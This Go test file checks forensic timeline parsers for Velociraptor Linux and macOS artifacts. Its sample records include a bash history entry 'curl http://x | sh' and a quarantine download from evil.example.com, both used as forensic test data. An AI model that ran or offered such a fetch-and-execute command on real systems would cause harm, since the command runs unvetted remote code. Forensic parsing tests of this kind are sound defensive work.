package main

import (
	"testing"

	"github.com/joeavanzato/velo-timeline-creator/artifact_structs"
	"github.com/rs/zerolog"
)

func runUnixParser(t *testing.T, artifact string, source string, lines ...string) [][]string {
	t.Helper()
	if !artifact_structs.HasUnixTimelineParser(artifact) {
		t.Fatalf("%s: no Linux/macOS parser registered", artifact)
	}
	out := make(chan []string, 64)
	artifact_structs.ProcessUnixTimeline(artifact, source, "HOST1", lines, out, zerolog.Nop())
	close(out)
	rows := make([][]string, 0)
	for row := range out {
		rows = append(rows, row)
	}
	return rows
}

// Rows marked "golden" are copied from Velociraptor's own test outputs (artifacts/testdata/server/testcases); the rest
// follow the artifact YAML's final SELECT.
func TestUnixTimelineParsers(t *testing.T) {
	cases := []struct {
		name, artifact, source, line string
		want                         []map[string]string // one map per expected row, in order
	}{
		{"journal (golden)", "Linux.Forensics.Journal", "",
			`{"System":{"Seq":4837,"Timestamp":"2024-07-19T07:52:28.539547Z","_TRANSPORT":"journal","_PID":3137,"_UID":1000,"_COMM":"systemd","_EXE":"/usr/lib/systemd/systemd","_CMDLINE":"/usr/lib/systemd/systemd --user","_SYSTEMD_UNIT":"user@1000.service","_BOOT_ID":"23a9","_HOSTNAME":"devbox"},"EventData":{"PRIORITY":6,"SYSLOG_IDENTIFIER":"systemd","MESSAGE":"Queued start job for default target default.target."},"_Source":"Linux.Forensics.Journal"}`,
			[]map[string]string{{"Timestamp": "2024-07-19T07:52:28.5395470Z", "Event Description": "systemd: Queued start job for default target default.target.",
				"Source Host": "devbox", "PID": "3137", "Process Path": "/usr/lib/systemd/systemd", "Command Line": "/usr/lib/systemd/systemd --user", "Metadata": "~Unit: user@1000.service"}}},
		{"journal uploads source ignored", "Linux.Forensics.Journal", "Uploads", `{"OSPath":"/var/log/journal/x.journal","Upload":{}}`, nil},
		{"wtmp login+logout (golden)", "Linux.Sys.LastUserLogin", "",
			`{"OSPath":"wtmp.1","login_Type":"USER_PROCESS","login_ID":"ts/9","login_PID":3435060,"login_Host":"192.168.1.2","login_User":"mic","login_IpAddr":"192.168.1.2","login_Terminal":"pts/9","login_time":"2023-12-21T15:54:24Z","logout_time":"2023-12-21T17:34:32Z"}`,
			[]map[string]string{
				{"Timestamp": "2023-12-21T15:54:24.0000000Z", "Timestamp Description": "Logon", "Destination User": "mic", "Source IP": "192.168.1.2", "PID": "3435060", "Evidence Path": "wtmp.1"},
				{"Timestamp": "2023-12-21T17:34:32.0000000Z", "Timestamp Description": "Logoff", "Event Type": "User Logoff"}}},
		{"wtmp session still open", "Linux.Sys.LastUserLogin", "",
			`{"login_Type":"USER_PROCESS","login_User":"bob","login_Terminal":"tty1","login_time":"2023-12-21T15:54:24Z","logout_time":null}`,
			[]map[string]string{{"Timestamp Description": "Logon", "Event Description": "bob logged on to tty1"}}},
		{"ssh login", "Linux.Syslog.SSHLogin", "",
			`{"Time":"2024-03-01T10:22:33Z","IP":"10.0.0.9","Result":"Failed","Method":"password","AttemptedUser":"root","OSPath":"/var/log/auth.log"}`,
			[]map[string]string{{"Event Type": "SSH Login Failed", "Source IP": "10.0.0.9", "Destination User": "root", "Evidence Path": "/var/log/auth.log"}}},
		{"pslist", "Linux.Sys.Pslist", "",
			`{"Pid":812,"Ppid":1,"Name":"sshd","CommandLine":"/usr/sbin/sshd -D","Exe":"/usr/sbin/sshd","Hash":{"MD5":"x","SHA1":"y","SHA256":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"},"Username":"root","CreateTime":"2024-03-01T09:00:00Z","RSS":1,"Deleted":false}`,
			[]map[string]string{{"Timestamp Description": "Process Started", "PID": "812", "Process Path": "/usr/sbin/sshd", "Source User": "root",
				"Hash": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}}},
		{"file finder merges equal times", "Linux.Search.FileFinder", "",
			`{"OSPath":"/tmp/x.sh","Mode":420,"Size":10,"MTime":"2024-03-01T10:00:00Z","ATime":"2024-03-02T10:00:00Z","CTime":"2024-03-01T10:00:00Z","Hash":null}`,
			[]map[string]string{
				{"Timestamp": "2024-03-01T10:00:00.0000000Z", "Timestamp Description": "Modified, Changed", "Source File": "/tmp/x.sh", "Evidence Path": ""},
				{"Timestamp": "2024-03-02T10:00:00.0000000Z", "Timestamp Description": "Accessed"}}},
		{"netstat enriched", "Linux.Network.NetstatEnriched", "",
			`{"Laddr":"10.0.0.5","Lport":22,"Raddr":"10.0.0.9","Rport":51000,"Pid":812,"Status":"ESTABLISHED","ProcInfo":{"Name":"sshd","Exe":"/usr/sbin/sshd","CommandLine":"sshd: bob","Username":"root","CreateTime":"2024-03-01T09:00:00Z"},"CallChain":"systemd -> sshd"}`,
			[]map[string]string{{"Timestamp": "2024-03-01T09:00:00.0000000Z", "Source IP": "10.0.0.5", "Source Port": "22", "Destination Host": "10.0.0.9", "Process Path": "/usr/sbin/sshd", "Metadata": "~RemotePort: 51000"}}},
		{"snaps (golden)", "Linux.Debian.Packages", "Snaps",
			`{"Name":"postman","Status":"active","InstalledSize":"487 kB","Publisher":"Canonical","InstalledAt":"2024-04-05T07:13:42.855089577Z","Version":"0.9","Channel":"latest/stable"}`,
			[]map[string]string{{"Timestamp": "2024-04-05T07:13:42.8550895Z", "Timestamp Description": "Installed", "Event Description": "Snap installed: postman 0.9", "Channel": ""}}},
		{"dpkg source has no time", "Linux.Debian.Packages", "DebPackages", `{"Package":"bash","Version":"5.1"}`, nil},
		{"exchange prefix + apt history", "Exchange.Linux.Sys.APTHistory", "",
			`{"OSPath":"/var/log/apt/history.log","Event":{"StartDate":"2023-05-10  12:34:56","CommandLine":"apt install nmap","RequestedBy":"alice (1000)","Install":"nmap:amd64 (7.80)","EndDate":"2023-05-10  12:35:01"}}`,
			[]map[string]string{{"Timestamp": "2023-05-10T12:34:56.0000000Z", "Event Type": "APT Install", "Source User": "alice", "Command Line": "apt install nmap"}}},
		{"docker epoch seconds", "Exchange.Linux.Applications.Docker.Ps", "",
			`{"Id":"abc","Names":["/web"],"Image":"nginx","Command":"nginx -g daemon off;","Created":1700000000,"State":"running"}`,
			[]map[string]string{{"Timestamp": "2023-11-14T22:13:20.0000000Z", "Command Line": "nginx -g daemon off;"}}},
		{"access log skips unparsed lines", "Exchange.Generic.CommonLogFormat.AccessLogs", "", `{"Time":null,"ClientIP":null}`, nil},
		{"access log", "Exchange.Generic.CommonLogFormat.AccessLogs", "",
			`{"Time":"2024-03-01T10:00:00Z","ClientIP":"203.0.113.7","RequestMethod":"POST","RequestURL":"/upload.php","ResponseStatus":200,"UserAgent":"\"curl/8\"","OSPath":"/var/log/apache2/access.log"}`,
			[]map[string]string{{"Source IP": "203.0.113.7", "Event Description": "POST /upload.php 200", "Metadata": "~UserAgent: curl/8"}}},
		{"quarantine", "MacOS.System.QuarantineEvents", "",
			`{"DownloadTime":"2024-02-01T08:00:00Z","DownloadURL":"https://evil.example.com/a.dmg","Origin":"","AgentName":"Safari","User":"bob"}`,
			[]map[string]string{{"Destination Host": "evil.example.com", "Source User": "bob", "Process Path": "Safari"}}},
		{"mac users: one row per set time", "MacOS.System.Users", "",
			`{"Name":"bob","Uid":"501","CreationTime":"2023-01-01T00:00:00Z","FailedLoginTimestamp":"1970-01-01T00:00:00Z","PasswordLastSetTime":"2023-06-01T00:00:00.5Z"}`,
			[]map[string]string{{"Event Type": "User Account Created"}, {"Event Type": "User Password Set"}}},
		{"launchd", "MacOS.Detection.Autoruns", "LaunchAgentsDaemons",
			`{"OSPath":"/Library/LaunchDaemons/com.x.plist","Mtime":"2024-01-01T00:00:00Z","Program":"/usr/local/bin/x","LaunchdConfig":{"Label":"com.x","ProgramArguments":["/usr/local/bin/x","--daemon"],"RunAtLoad":true},"Hash":null}`,
			[]map[string]string{{"Command Line": "/usr/local/bin/x --daemon", "Source File": "/Library/LaunchDaemons/com.x.plist", "Metadata": "~RunAtLoad: true"}}},
		{"fsevents skips end-of-transaction", "MacOS.Forensics.FSEvents", "", `{"SourceFile":"fs_events_1","EntryPath":"","EntryFlags":"EndOfTransaction, IsDirectory"}`, nil},
		{"knowledgeC local time shifted to UTC", "Exchange.MacOS.Applications.KnowledgeC", "Application Activities",
			`{"OffsetGMT":-5,"Start":"2024-03-01 09:00:00","End":"2024-03-01 09:10:00","Usage":600,"StreamName":"/app/inFocus","StreamValue":"com.apple.Terminal"}`,
			[]map[string]string{{"Timestamp": "2024-03-01T14:00:00.0000000Z", "Process Path": "com.apple.Terminal"}}},
		{"bash session subquery time", "Exchange.MacOS.Sys.BashHistory", "Sessions",
			`{"Line":"curl http://x | sh","SessionStarted":[{"Btime":"2024-03-01T09:00:00Z"}],"SessionEnded":"2024-03-01T10:00:00Z","FullPath":"/Users/bob/.bash_sessions/A.history"}`,
			[]map[string]string{{"Timestamp": "2024-03-01T09:00:00.0000000Z", "Command Line": "curl http://x | sh"}}},
		{"unified log parser spaced columns", "Exchange.MacOS.UnifiedLogParser", "",
			`{"Timestamp":"2024-03-01T09:00:00.123Z","Event Type":"logEvent","Subsystem":"com.apple.xpc","Category":"","PID":42,"Process":"/usr/libexec/x","Message":"hello"}`,
			[]map[string]string{{"Event Description": "com.apple.xpc: hello", "PID": "42", "Process Path": "/usr/libexec/x"}}},
	}
	for _, c := range cases {
		rows := runUnixParser(t, c.artifact, c.source, c.line)
		if len(rows) != len(c.want) {
			t.Errorf("%s: got %d rows, want %d: %q", c.name, len(rows), len(c.want), rows)
			continue
		}
		for i, want := range c.want {
			want["Computer"] = "HOST1"
			want["Artifact"] = c.artifact
			expectColumns(t, c.name, rows[i], want)
		}
	}
}
